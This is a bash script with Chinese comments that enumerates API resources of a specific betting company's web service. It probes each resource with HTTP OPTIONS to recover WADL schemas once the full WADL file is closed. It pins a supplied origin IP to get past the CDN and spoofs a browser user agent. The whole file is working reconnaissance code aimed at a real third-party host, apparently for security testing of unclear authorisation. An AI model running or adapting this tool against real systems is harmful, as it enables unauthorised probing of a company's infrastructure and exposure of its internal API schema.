#!/usr/bin/env bash
# MozzartWS：application.wadl 被关（404）时，用 HTTP OPTIONS 逐资源取回单资源 WADL
# 用法: bash mozzartws_opt_wadl_enum.sh <HOST> [CTX] [ORIGIN_IP] [paths_file] [UA]
# 例:   bash mozzartws_opt_wadl_enum.sh api.mozzartbet.com /MozzartWS 37.77.169.11 paths.txt
set -u

HOST=${1:?usage: $0 <HOST> [CTX] [ORIGIN_IP] [paths_file] [UA]}
CTX=${2:-/MozzartWS}
ORIGIN_IP=${3:-}
PATHS=${4:-paths.txt}
UA=${5:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36}

CURL=(curl -sk --noproxy '*')
if [ -n "$ORIGIN_IP" ]; then
  CURL+=(--resolve "$HOST:443:$ORIGIN_IP")
fi
BASE="https://$HOST$CTX"
TMPD=$(mktemp -d)
trap 'rm -rf "$TMPD"' EXIT

echo "[*] base=$BASE  paths=$PATHS  origin_ip=${ORIGIN_IP:-<dns>}"

# 0) 先看全量 WADL 是否还开着（开着就省事，直接解析路径）
code=$("${CURL[@]}" -o "$TMPD/app.wadl" -w '%{http_code}' "$BASE/application.wadl?detail=true")
size=$(wc -c < "$TMPD/app.wadl" | tr -d ' ')
echo "[0] application.wadl?detail=true -> $code ${size}B"
if [ "$code" = "200" ] && grep -q 'generatedBy=' "$TMPD/app.wadl" 2>/dev/null; then
  echo "[0] 全量 WADL 可用，直接解析路径："
  grep -o 'path="external\.json/[^"]*"' "$TMPD/app.wadl" | cut -d'"' -f2 \
    | sed 's#^external\.json/##' | sort -u > "$TMPD/paths_from_wadl.txt"
  echo "    命中 $(wc -l < "$TMPD/paths_from_wadl.txt") 条，已写入 $TMPD/paths_from_wadl.txt"
  echo "    建议直接: cat $TMPD/paths_from_wadl.txt   (本脚本继续按 $PATHS 逐条打 OPTIONS)"
fi

[ -f "$PATHS" ] || { echo "[!] 路径文件 $PATHS 不存在，先准备清单（每行一个资源名，不带 external.json/ 前缀）"; exit 1; }

ok=0; fail=0; n=0
while IFS= read -r p; do
  p=$(echo "$p" | tr -d '\r' | sed 's/^[[:space:]]*//; s/[[:space:]]*$//')
  [ -z "$p" ] && continue
  case "$p" in \#*) continue;; esac
  n=$((n+1))
  url="$BASE/external.json/$p"
  meta=$("${CURL[@]}" -X OPTIONS -A "$UA" -D "$TMPD/h" -o "$TMPD/b" -w '%{http_code} %{size_download} %{content_type}' "$url")
  body="$TMPD/b"
  methods=$(grep -o 'method id="[^"]*" name="[^"]*"' "$body" 2>/dev/null | sed 's/method id="//; s/" name="/ /; s/"$//' | paste -sd';' -)
  params=$(grep -o '<param name="[^"]*"[^>]*style="query"[^>]*' "$body" 2>/dev/null \
            | sed -n 's/.*name="\([^"]*\)".*type="\([^"]*\)".*/\1:\2/p' | paste -sd',' -)
  if echo "$meta" | grep -q '^200' && grep -q 'wadl.dev.java.net' "$body" 2>/dev/null; then
    ok=$((ok+1))
    echo "[+] $p  $meta  method=[${methods:-?}]  query=[${params:--}]"
  else
    fail=$((fail+1))
    echo "[-] $p  $meta"
  fi
done < "$PATHS"

echo "[=] 共 $n 条：200/WADL $ok 条，其余 $fail 条"
echo "[=] 判据：200 + 正文含 wadl.dev.java.net + method id= 即成立"
echo "    同资源匿名 POST 若为 401 \"access control validation!\"，说明只泄露 schema，不写数据面结论"